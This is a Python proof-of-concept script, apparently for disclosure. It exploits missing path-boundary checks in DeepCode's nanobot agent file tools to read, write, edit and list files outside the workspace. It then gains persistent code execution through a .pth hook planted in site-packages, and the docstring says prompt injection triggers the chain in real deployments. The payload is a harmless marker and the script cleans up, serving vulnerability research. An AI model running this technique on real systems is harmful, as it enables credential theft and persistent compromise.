#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
PoC — DeepCode v1.2.0 file tools missing path boundary validation leading to arbitrary file read/write (dynamic exploitation)
========================================================================================
CWE-73: External Control of File Name or Path
(path traversal semantics as a companion from the same root cause: CWE-22; the missing
boundary validation itself is classified as CWE-73)

Affected product: DeepCode v1.2.0 (built-in nanobot Agent runtime, nanobot-ai 0.1.3.post5)
Affected components (code paths):
    - nanobot/nanobot/agent/tools/filesystem.py:9-14
        The boundary check in _resolve_path() is written as
        `if allowed_dir and not str(resolved).startswith(str(allowed_dir.resolve()))`:
        when allowed_dir is None the left operand short-circuits the condition and the
        entire directory-containment check is skipped, directly returning the arbitrary
        absolute path resolved by Path(path).expanduser().resolve().
    - nanobot/nanobot/agent/tools/filesystem.py:20-21, 58-59, 95-96, 147-148
        The constructor parameter of all four file tools (ReadFileTool / WriteFileTool /
        EditFileTool / ListDirTool) is allowed_dir: Path | None = None; a default
        instance carries no workspace boundary at all.
    - nanobot/nanobot/config/schema.py:204-209
        ToolsConfig.restrict_to_workspace: bool = False (line 209, comment
        "If true, restrict all tool access to workspace directory"),
        so the factory default does not restrict the tools' file access scope.
    - nanobot/nanobot/agent/loop.py:54, 67, 85-90
        The AgentLoop constructor parameter restrict_to_workspace defaults to False
        (line 54); in _register_default_tools(),
        `allowed_dir = self.workspace if self.restrict_to_workspace else None`
        (line 88) passes None to the four file tools (ReadFile / WriteFile / EditFile /
        ListDir) by default.
    - nanobot/nanobot/agent/subagent.py:42, 105
        SubagentManager inherits the same default (line 42,
        restrict_to_workspace: bool = False); line 105 likewise passes
        allowed_dir=None to ReadFileTool / WriteFileTool / ListDirTool in
        unrestricted mode (subagents register 3 file tools).

Vulnerability summary:
  nanobot (the Agent runtime built into DeepCode) uses _resolve_path() to enforce a
  "path must be inside the workspace" containment check on the file tools, but that
  check presumes allowed_dir is non-empty: when allowed_dir is None,
  `if allowed_dir and ...` short-circuits and the check is skipped entirely. The
  allowed_dir of the four file tools defaults to None anyway, ToolsConfig.restrict_to_workspace
  defaults to False out of the box, and AgentLoop and SubagentManager pass None straight
  to all file tools under the same default. Consequently the path argument of
  LLM-generated write_file / read_file / edit_file / list_dir tool calls (normal calls
  or calls induced by prompt injection) is completely unrestricted: files outside the
  Agent workspace can be read, written, rewritten, and enumerated at will; after writing
  a .pth site-hook file into Python site-packages, the interpreter executes the
  attacker's code on its next startup, escalating to persistent code execution.

Trigger conditions:
  1. Satisfied by factory defaults: ToolsConfig.restrict_to_workspace defaults to False
     (schema.py:209), the four file tools' allowed_dir defaults to None
     (filesystem.py:20-21/58-59/95-96/147-148), and no restrict_to_workspace=True
     preset exists in the repository.
  2. Pure library verification: import nanobot in the deployment venv and instantiate
     WriteFileTool / ReadFileTool directly (no server, LLM, Docker, or internet needed).
  3. The real remote chain requires an administrator to enable at least one chat channel
     (all 8 channels default to enabled=False) plus prompt injection to make the LLM
     generate file tool calls carrying attacker-chosen paths.
  4. The Agent process has filesystem read/write permission for the target paths (as the
     system user running the Agent).

Impact:
  - Arbitrary file read outside the workspace (credential/token/config theft), write
    (config overwrite, backdoor planting), rewrite (EditFileTool), and directory
    enumeration (ListDirTool).
  - Writing persistence/execution carriers (a .pth in Python site-packages, ~/.bashrc,
    ~/.ssh/authorized_keys, cron, git hooks, etc.) escalates to persistent code execution.

Verification logic (dynamic exploitation: default-value assertions -> baseline with no
evidence -> root-cause function behavior probe -> default tools really read/write files
outside the workspace -> dispatch via the Agent registration surface -> .pth persistence
-> new interpreter executes it -> cleanup back to zero):
  [PREREQ]  Dynamically import nanobot and read the package version; confirm the file
            tool implementation comes from the audited source.
  [STEP 1]  Assert defaults: ToolsConfig.restrict_to_workspace is False; the four file
            tools' _allowed_dir are all None; the four file tools registered by the
            default AgentLoop have _allowed_dir all None; the AgentLoop /
            SubagentManager restriction switches are both False.
  [STEP 2]  Baseline: the marker does not exist before the attack; create the workspace
            sandbox; create the victim directory and a fake credentials file outside
            the workspace.
  [STEP 3]  Root-cause behavior probe: _resolve_path(path outside the workspace, None)
            returns it verbatim; the same path with allowed_dir=workspace raises
            PermissionError (proving the check exists but is short-circuited by None);
            a ../ path resolves outside the workspace when None.
  [STEP 4]  Dynamic exploitation: the default WriteFileTool writes POC_EXECUTED to
            <TEMP>\poc_marker.txt (outside the workspace), returning
            "Successfully wrote 12 bytes ..."; ReadFileTool reads back POC_EXECUTED;
            reads the fake credentials file outside the workspace; EditFileTool
            rewrites a file outside the workspace; ListDirTool enumerates a directory
            outside the workspace; a ../ relative path escapes and writes a file; then
            dispatch read_file / write_file via the AgentLoop default registration
            surface (same path as an LLM tool call).
  [STEP 5]  Impact escalation: the default WriteFileTool writes a .pth site hook into
            the interpreter's site-packages; launching a new Python process
            (sys.executable) triggers automatic execution, with the code-execution
            evidence <TEMP>\poc_exec_marker.txt = POC_EXECUTED.
  [STEP 6]  Cleanup: delete the .pth, all markers, the sandbox, and the victim
            directory; start a new interpreter again to confirm the .pth is removed
            and no evidence is produced any more; the environment is back to zero.

Test environment:
  - Windows 11; DeepCode v1.2.0 deployment venv (Python 3.13.5, nanobot installed editable)
  - nanobot-ai 0.1.3.post5 (nanobot.__version__ = 0.1.0)
  - No server / no LLM / no network / no docker needed

Usage:
  python PoC.py
  (must use an interpreter that can import nanobot; in the deployment environment use
  the deployment venv's python.exe)
"""

import asyncio
import atexit
import importlib.metadata as md
import os
import pathlib
import shutil
import subprocess
import sys
import sysconfig
import tempfile
import time
import warnings

warnings.filterwarnings("ignore")  # suppress harmless warnings such as pydantic_settings

# Defense: if the script/current directory contains a same-named nanobot package, it would
# shadow the installed package under test -> pop that path.
try:
    if sys.path:
        _p0 = sys.path[0]
        if _p0 == "" or (_p0 and os.path.isdir(os.path.join(_p0, "nanobot"))):
            sys.path.pop(0)
except Exception:
    pass

# ============ Neutral naming (carries no internal IDs / host username info) ============
TEMP_ROOT = tempfile.gettempdir()
HOME_DIR = os.path.expanduser("~")

MARKER = os.path.join(TEMP_ROOT, "poc_marker.txt")
MARKER_DISPLAY = os.path.join("<TEMP>", "poc_marker.txt")
MARKER_CONTENT = "POC_EXECUTED"

AGENT_MARKER = os.path.join(TEMP_ROOT, "poc_agent_marker.txt")
AGENT_MARKER_DISPLAY = os.path.join("<TEMP>", "poc_agent_marker.txt")
AGENT_CONTENT = "AGENT_TOOL_WRITE_OK"

EXEC_MARKER = os.path.join(TEMP_ROOT, "poc_exec_marker.txt")
EXEC_MARKER_DISPLAY = os.path.join("<TEMP>", "poc_exec_marker.txt")

PTH_NAME = "poc_site_hook.pth"

# The workspace (agent workspace) and the "outside the workspace" victim directory both
# live under one temporary root directory
ROOT = tempfile.mkdtemp(prefix="poc_work_")
WORKSPACE = os.path.join(ROOT, "poc_sandbox")
VICTIM_DIR = os.path.join(ROOT, "victim_a")
VICTIM_FILE = os.path.join(VICTIM_DIR, "credentials.txt")
EDIT_TARGET = os.path.join(VICTIM_DIR, "notes.txt")
TRAVERSAL_FILE = os.path.join(ROOT, "poc_traversal.txt")
TRAVERSAL_CONTENT = "POC_TRAVERSAL"

SITE_PACKAGES = sysconfig.get_paths().get("purelib") or sysconfig.get_paths().get("platlib")
PTH_PATH = os.path.join(SITE_PACKAGES, PTH_NAME) if SITE_PACKAGES else None
PTH_DISPLAY = os.path.join("<SITE-PACKAGES>", PTH_NAME)

# ANSI colors (terminal output styling, consistent with the existing PoCs)
C = {
    "cyan": "\033[1;36m",
    "yellow": "\033[1;33m",
    "green": "\033[92m",
    "red": "\033[91m",
    "reset": "\033[0m",
}

PASSED = 0
FAILED = 0


def check(name: str, condition: bool, detail: str = "") -> None:
    """Record the result of a single check, printed as [PASS] / [FAIL] (green/red)."""
    global PASSED, FAILED
    if condition:
        PASSED += 1
        print(f"  {C['green']}[PASS]{C['reset']} {name}  {detail}")
    else:
        FAILED += 1
        print(f"  {C['red']}[FAIL]{C['reset']} {name}  {detail}")


def section(title: str) -> None:
    """Print a yellow step title."""
    print(f"\n{C['yellow']}{title}{C['reset']}")


def neutral(text) -> str:
    """Replace host-absolute paths in output with neutral placeholders to avoid showing
    the host username/paths."""
    s = str(text)
    pairs = []
    if SITE_PACKAGES:
        pairs.append((SITE_PACKAGES, "<SITE-PACKAGES>"))
    pairs.extend([
        (WORKSPACE, "<WORKSPACE>"),
        (VICTIM_DIR, "<VICTIM>"),
        (ROOT, "<WORK>"),
        (TEMP_ROOT, "<TEMP>"),
    ])
    if HOME_DIR:
        pairs.append((HOME_DIR, "<HOME>"))
    for real, fake in pairs:
        if real:
            s = s.replace(real, fake)
    return s


def is_inside(path, root) -> bool:
    """Decide whether path is inside the root directory (path-prefix comparison after normalization)."""
    p = os.path.normcase(os.path.abspath(str(path)))
    r = os.path.normcase(os.path.abspath(str(root)))
    return p == r or p.startswith(r + os.sep)


def run_async(coro) -> str:
    """Run a coroutine and return the string result; exceptions become strings for easy check verdicts."""
    try:
        return asyncio.run(coro)
    except Exception as e:
        return f"<exception: {type(e).__name__}: {e}>"


def banner() -> None:
    """Print a cyan title banner."""
    print(C["cyan"] + "=" * 72 + C["reset"])
    print(C["cyan"] + "  DeepCode v1.2.0 (built-in nanobot Agent runtime)")
    print("  File tools missing path boundary validation -> arbitrary file read/write (CWE-73)")
    print("  (dynamic exploitation PoC: really writes/reads back outside the workspace with default configuration, and escalates to code execution)")
    print(C["cyan"] + "=" * 72 + C["reset"])
    print()


def summary_and_exit() -> None:
    """Print the summary and exit according to the result."""
    print()
    print(C["cyan"] + "=" * 72 + C["reset"])
    print(f"{C['cyan']}  Result: {PASSED} passed / {FAILED} failed{C['reset']}")
    print(C["cyan"] + "=" * 72 + C["reset"])
    if FAILED == 0:
        print(f"  {C['green']}*** Vulnerability confirmed: file tools default to allowed_dir=None and the config does not restrict "
              f"the workspace by default; arbitrary file read/write/rewrite/enumeration outside the workspace holds, and can escalate "
              f"to code execution via a .pth site hook ***{C['reset']}")
        sys.exit(0)
    else:
        print(f"  {C['red']}*** Verification failed: some steps did not pass ***{C['reset']}")
        sys.exit(1)


# Safety net: no matter how the script exits, make sure the .pth and test files are removed
# (a leftover .pth re-executes on every interpreter startup and must be cleaned unconditionally).
def _safety_cleanup() -> None:
    for p in (PTH_PATH, MARKER, AGENT_MARKER, TRAVERSAL_FILE, EXEC_MARKER):
        try:
            if p and os.path.exists(p):
                os.remove(p)
        except Exception:
            pass
    try:
        shutil.rmtree(ROOT, ignore_errors=True)
    except Exception:
        pass


atexit.register(_safety_cleanup)

banner()

# ============ PREREQ: environment and version ============
section("[PREREQ] Environment and version checks")
print("  Target: nanobot file tools (read_file / write_file / edit_file / list_dir)")
try:
    import nanobot
    import nanobot.agent.tools.filesystem as fs_mod
    from nanobot.agent.tools.filesystem import (
        ReadFileTool,
        WriteFileTool,
        EditFileTool,
        ListDirTool,
        _resolve_path,
    )

    check("target package nanobot importable", True, f"module={neutral(nanobot.__file__)}")
except Exception as e:
    check("target package nanobot importable", False, f"{type(e).__name__}: {e}")
    print("\n[ABORT] Cannot import nanobot; run this PoC in a deployment venv where nanobot is installed.")
    summary_and_exit()

attr_ver = getattr(nanobot, "__version__", None)
try:
    meta_ver = md.version("nanobot-ai")
except Exception:
    meta_ver = None

check(
    "nanobot package version readable at runtime (__version__ / importlib.metadata)",
    bool(attr_ver or meta_ver),
    f"__version__={attr_ver} | nanobot-ai=={meta_ver}",
)
check(
    "distribution version is the affected nanobot-ai 0.1.3.post5",
    meta_ver == "0.1.3.post5",
    f"nanobot-ai=={meta_ver}",
)

fs_path = os.path.abspath(fs_mod.__file__)
check(
    "file tool implementation sourced from the audited code (nanobot/agent/tools/filesystem.py)",
    os.path.exists(fs_path)
    and fs_path.replace("\\", "/").endswith("nanobot/agent/tools/filesystem.py"),
    "nanobot/agent/tools/filesystem.py",
)

# Create the workspace directory first (the default AgentLoop below uses it as workspace)
os.makedirs(WORKSPACE, exist_ok=True)

# ============ STEP 1: default-value assertions ============
section("[STEP 1] Default-value assertions: the factory configuration has no file boundary at all")

from nanobot.config.schema import ToolsConfig  # noqa: E402

check(
    "config-layer ToolsConfig.restrict_to_workspace defaults to False",
    ToolsConfig().restrict_to_workspace is False,
    "schema.py:209 default deployment anchor",
)

w_default = WriteFileTool()
r_default = ReadFileTool()
e_default = EditFileTool()
l_default = ListDirTool()
check("WriteFileTool default allowed_dir=None (no boundary by default)",
      w_default._allowed_dir is None, f"value={w_default._allowed_dir!r}")
check("ReadFileTool default allowed_dir=None (no boundary by default)",
      r_default._allowed_dir is None, f"value={r_default._allowed_dir!r}")
check("EditFileTool default allowed_dir=None (no boundary by default)",
      e_default._allowed_dir is None, f"value={e_default._allowed_dir!r}")
check("ListDirTool default allowed_dir=None (no boundary by default)",
      l_default._allowed_dir is None, f"value={l_default._allowed_dir!r}")

# Default composition root: construct the AgentLoop (placeholder provider, no LLM/network calls made)
loop_obj = None
agent_err = ""
try:
    from nanobot.agent.loop import AgentLoop
    from nanobot.bus.queue import MessageBus
    from nanobot.providers.base import LLMProvider, LLMResponse

    class _StubProvider(LLMProvider):
        """Placeholder provider used only to construct the AgentLoop; chat() makes no network calls."""

        async def chat(self, messages, tools=None, model=None,
                       max_tokens=4096, temperature=0.7):
            return LLMResponse(content="stub")

        def get_default_model(self):
            return "stub-model"

    loop_obj = AgentLoop(
        bus=MessageBus(),
        provider=_StubProvider(),
        workspace=pathlib.Path(WORKSPACE),
    )
except Exception as e:
    agent_err = f"{type(e).__name__}: {e}"

_FILE_TOOL_NAMES = ("read_file", "write_file", "edit_file", "list_dir")
_tools_all_none = False
if loop_obj is not None:
    _tools_all_none = all(
        getattr(loop_obj.tools.get(n), "_allowed_dir", "missing") is None
        for n in _FILE_TOOL_NAMES
    )
check(
    "all four file tools registered by the default AgentLoop have allowed_dir=None",
    _tools_all_none,
    neutral(agent_err) if agent_err else f"tools={list(_FILE_TOOL_NAMES)}",
)
check(
    "AgentLoop.restrict_to_workspace defaults to False",
    loop_obj is not None and loop_obj.restrict_to_workspace is False,
    neutral(agent_err) if agent_err
    else f"value={getattr(loop_obj, 'restrict_to_workspace', None)!r}",
)
check(
    "SubagentManager.restrict_to_workspace defaults to False (subagents inherit the same default)",
    loop_obj is not None
    and getattr(loop_obj.subagents, "restrict_to_workspace", None) is False,
    neutral(agent_err) if agent_err
    else f"value={getattr(getattr(loop_obj, 'subagents', None), 'restrict_to_workspace', None)!r}",
)

# ============ STEP 2: baseline (zero to one) ============
section("[STEP 2] Baseline: no evidence before the attack; the victim file lies outside the workspace")

# Zeroed starting point: delete leftovers from a previous run (including a possibly leftover .pth)
for stale in (MARKER, AGENT_MARKER, EXEC_MARKER, TRAVERSAL_FILE, PTH_PATH):
    try:
        if stale and os.path.exists(stale):
            os.remove(stale)
    except Exception:
        pass

os.makedirs(VICTIM_DIR, exist_ok=True)
with open(VICTIM_FILE, "w", encoding="utf-8") as f:
    f.write("token = POC_FAKE_TOKEN\n")
with open(EDIT_TARGET, "w", encoding="utf-8") as f:
    f.write("STATUS=SAFE\n")

check("marker absent before the attack (zero-to-one baseline)", not os.path.exists(MARKER),
      MARKER_DISPLAY)
check("workspace sandbox created", os.path.isdir(WORKSPACE),
      os.path.join("<WORK>", "poc_sandbox"))
check(
    "victim directory and fake credentials file created and located outside the workspace",
    os.path.isfile(VICTIM_FILE)
    and os.path.isfile(EDIT_TARGET)
    and not is_inside(VICTIM_DIR, WORKSPACE),
    os.path.join("<VICTIM>", "credentials.txt"),
)

# ============ STEP 3: root-cause function behavior probe ============
section("[STEP 3] Root-cause behavior probe: _resolve_path skips the check when allowed_dir=None")

res_none = None
err_none = None
try:
    res_none = _resolve_path(MARKER, None)
except Exception as e:
    err_none = e
check(
    "_resolve_path(absolute path outside the workspace, allowed_dir=None) returns verbatim without raising",
    err_none is None
    and res_none is not None
    and os.path.normcase(str(res_none))
    == os.path.normcase(os.path.abspath(MARKER)),
    neutral(err_none) if err_none else neutral(str(res_none)),
)

err_guard = None
try:
    _resolve_path(MARKER, pathlib.Path(WORKSPACE))
except PermissionError as e:
    err_guard = e
except Exception as e:
    err_guard = e
check(
    "the same path with allowed_dir=workspace raises PermissionError (the check exists but is short-circuited by None)",
    isinstance(err_guard, PermissionError),
    neutral(err_guard) if err_guard else "not blocked",
)

res_trav = None
err_trav = None
try:
    res_trav = _resolve_path(os.path.join(WORKSPACE, "..", "poc_traversal.txt"), None)
except Exception as e:
    err_trav = e
check(
    "a ../ relative path resolves outside the workspace when allowed_dir=None",
    err_trav is None and res_trav is not None and not is_inside(str(res_trav), WORKSPACE),
    neutral(err_trav) if err_trav else neutral(str(res_trav)),
)

# ============ STEP 4: dynamic exploitation (default tools really read/write files outside the workspace) ============
section("[STEP 4] Dynamic exploitation: default tools really read/write files outside the workspace")

write_msg = run_async(WriteFileTool().execute(MARKER, MARKER_CONTENT))
check(
    "default WriteFileTool writes a file outside the workspace (returns Successfully wrote 12 bytes)",
    "Successfully wrote" in write_msg and "12 bytes" in write_msg,
    neutral(write_msg),
)
check("marker file really written to disk (outside the workspace)", os.path.isfile(MARKER),
      MARKER_DISPLAY)

read_back = run_async(ReadFileTool().execute(MARKER))
check(
    "default ReadFileTool reads back POC_EXECUTED (arbitrary file read)",
    read_back.strip() == MARKER_CONTENT,
    f"content={read_back.strip()!r}",
)
check(
    "marker located outside the agent workspace (proof of no boundary by default)",
    os.path.isfile(MARKER) and not is_inside(MARKER, WORKSPACE),
    f"{MARKER_DISPLAY} not inside " + os.path.join("<WORK>", "poc_sandbox") + "",
)

cred = run_async(ReadFileTool().execute(VICTIM_FILE))
check(
    "default ReadFileTool reads the fake credentials file outside the workspace (arbitrary file read)",
    "POC_FAKE_TOKEN" in cred,
    f"read {len(cred.splitlines())} lines",
)

edit_msg = run_async(EditFileTool().execute(EDIT_TARGET, "SAFE", "COMPROMISED"))
edited_content = ""
try:
    with open(EDIT_TARGET, encoding="utf-8", errors="replace") as f:
        edited_content = f.read()
except Exception:
    pass
check(
    "default EditFileTool rewrites a file outside the workspace (arbitrary file rewrite)",
    "Successfully edited" in edit_msg and "COMPROMISED" in edited_content,
    f"content={edited_content.strip()!r}",
)

listing = run_async(ListDirTool().execute(VICTIM_DIR))
check(
    "default ListDirTool enumerates a directory outside the workspace (arbitrary directory enumeration)",
    "credentials.txt" in listing and "notes.txt" in listing,
    f"entry_count={len(listing.splitlines())}",
)

old_cwd = os.getcwd()
trav_msg = ""
try:
    os.chdir(WORKSPACE)
    trav_msg = run_async(
        WriteFileTool().execute(os.path.join("..", "poc_traversal.txt"),
                                TRAVERSAL_CONTENT)
    )
finally:
    try:
        os.chdir(old_cwd)
    except Exception:
        pass
trav_content = ""
try:
    with open(TRAVERSAL_FILE, encoding="utf-8", errors="replace") as f:
        trav_content = f.read()
except Exception:
    pass
check(
    "relative path ../ escapes the workspace and writes a file (path traversal semantics)",
    "Successfully wrote" in trav_msg and trav_content.strip() == TRAVERSAL_CONTENT,
    neutral(TRAVERSAL_FILE),
)

# Dispatched via the AgentLoop default registration surface (the same path an LLM tool call takes)
disp_read = ""
if loop_obj is not None:
    disp_read = run_async(loop_obj.tools.execute("read_file", {"path": MARKER}))
check(
    "agent default registration dispatches read_file and reads back POC_EXECUTED (same path as an LLM tool call)",
    isinstance(disp_read, str) and disp_read.strip() == MARKER_CONTENT,
    neutral(disp_read),
)

disp_write = ""
if loop_obj is not None:
    disp_write = run_async(loop_obj.tools.execute(
        "write_file", {"path": AGENT_MARKER, "content": AGENT_CONTENT}
    ))
agent_written = ""
try:
    if os.path.isfile(AGENT_MARKER):
        with open(AGENT_MARKER, encoding="utf-8", errors="replace") as f:
            agent_written = f.read()
except Exception:
    pass
check(
    "agent default registration dispatches write_file and successfully writes a file outside the workspace",
    "Successfully wrote" in disp_write and agent_written.strip() == AGENT_CONTENT,
    neutral(disp_write),
)

# ============ STEP 5: impact escalation (.pth site hook -> new interpreter executes code) ============
section("[STEP 5] Impact escalation: writing a .pth site hook -> a new interpreter executes code on startup")

check(
    "interpreter site-packages locatable (.pth write target)",
    bool(SITE_PACKAGES) and os.path.isdir(SITE_PACKAGES),
    neutral(SITE_PACKAGES),
)

pth_line = (
    "import pathlib; pathlib.Path(" + repr(EXEC_MARKER) + ").write_text("
    + repr(MARKER_CONTENT) + ")\n"
)
pth_msg = ""
if PTH_PATH:
    pth_msg = run_async(WriteFileTool().execute(PTH_PATH, pth_line))
check(
    "default WriteFileTool writes a .pth into interpreter site-packages (arbitrary write)",
    PTH_PATH is not None
    and "Successfully wrote" in pth_msg
    and os.path.isfile(PTH_PATH),
    PTH_DISPLAY,
)

spawn_ok = False
spawn_detail = ""
try:
    subprocess.run(
        [sys.executable, "-c", "pass"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        timeout=180,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
    )
    spawn_ok = True
except Exception as e:
    spawn_detail = f"{type(e).__name__}: {e}"
check(
    "new Python process started (sys.executable; the site module processes .pth automatically)",
    spawn_ok,
    spawn_detail,
)

time.sleep(1.0)
check(
    "new interpreter executes the .pth -> code-execution evidence written to disk",
    os.path.isfile(EXEC_MARKER),
    EXEC_MARKER_DISPLAY,
)
exec_content = ""
try:
    if os.path.isfile(EXEC_MARKER):
        with open(EXEC_MARKER, encoding="utf-8", errors="replace") as f:
            exec_content = f.read()
except Exception:
    pass
check(
    "code-execution evidence content = POC_EXECUTED",
    exec_content == MARKER_CONTENT,
    f"content={exec_content!r}",
)

# ============ STEP 6: cleanup and back to zero ============
section("[STEP 6] Clean up test artifacts and verify the environment is back to zero")

cleanup_errors = []


def _safe_remove(path) -> None:
    try:
        if path and os.path.exists(path) and os.path.isfile(path):
            os.remove(path)
    except Exception as e:
        cleanup_errors.append(f"{os.path.basename(str(path))}: {type(e).__name__}")


_safe_remove(PTH_PATH)
check(".pth site hook deleted", PTH_PATH is None or not os.path.exists(PTH_PATH),
      PTH_DISPLAY)
_safe_remove(MARKER)
check("attack marker deleted", not os.path.exists(MARKER), MARKER_DISPLAY)
_safe_remove(AGENT_MARKER)
check("agent-write marker deleted", not os.path.exists(AGENT_MARKER),
      AGENT_MARKER_DISPLAY)
_safe_remove(TRAVERSAL_FILE)
check("traversal-escape file deleted", not os.path.exists(TRAVERSAL_FILE),
      neutral(TRAVERSAL_FILE))
_safe_remove(EXEC_MARKER)
check("code-execution evidence deleted", not os.path.exists(EXEC_MARKER), EXEC_MARKER_DISPLAY)

shutil.rmtree(ROOT, ignore_errors=True)
check("workspace sandbox and victim directory cleaned up", not os.path.exists(ROOT),
      os.path.join("<TEMP>", "poc_work_*"))

# Second trigger: confirm the .pth is fully removed and a fresh interpreter start produces no evidence
try:
    subprocess.run(
        [sys.executable, "-c", "pass"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        timeout=180,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
    )
except Exception:
    pass
time.sleep(0.5)
check(
    "after cleanup a fresh interpreter start produces no evidence (the .pth is fully removed)",
    not os.path.exists(EXEC_MARKER),
    EXEC_MARKER_DISPLAY,
)
check(
    "environment back to zero (no test residue)",
    not os.path.exists(MARKER)
    and not os.path.exists(AGENT_MARKER)
    and not os.path.exists(TRAVERSAL_FILE)
    and not os.path.exists(EXEC_MARKER)
    and (PTH_PATH is None or not os.path.exists(PTH_PATH))
    and not os.path.exists(ROOT),
    "; ".join(cleanup_errors) if cleanup_errors else "",
)

summary_and_exit()
